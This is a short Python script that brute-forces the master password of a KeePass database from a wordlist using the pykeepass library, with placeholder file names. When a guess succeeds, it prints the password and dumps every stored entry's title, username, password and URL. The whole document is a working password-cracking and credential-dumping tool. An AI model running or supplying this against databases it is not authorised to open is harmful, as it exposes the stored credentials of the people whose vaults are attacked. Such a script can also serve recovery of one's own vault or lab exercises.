from pykeepass import PyKeePass
from pykeepass.exceptions import CredentialsError
import sys

# Configuration
db_file = '{NAME}.kdbx'
wordlist = '{FILENAME}'

print(f"[*] Starting brute-force on {db_file}...")

# Open wordlist with latin-1 to avoid encoding crashes on special characters
with open(wordlist, 'r', encoding='latin-1') as f:
    for count, line in enumerate(f, 1):
        password = line.strip()
        
        # Simple progress tracker
        if count % 100 == 0:
            print(f"[*] Tested {count} passwords...", end='\r')
            
        try:
            # The actual crack attempt
            kp = PyKeePass(db_file, password=password)
            
            print(f"\n\n[!] SUCCESS! Password found: {password}")
            print("-" * 40)
            
            # Dump all entries automatically
            for entry in kp.entries:
                print(f"Title:    {entry.title}")
                print(f"User:     {entry.username}")
                print(f"Password: {entry.password}")
                print(f"URL:      {entry.url}")
                print("-" * 40)
            
            sys.exit(0)
            
        except CredentialsError:
            continue
        except Exception as e:
            # Catching rare errors like file locks
            print(f"\n[?] Error on {password}: {e}")

print("\n[!] Finished: Password not found in this wordlist.")
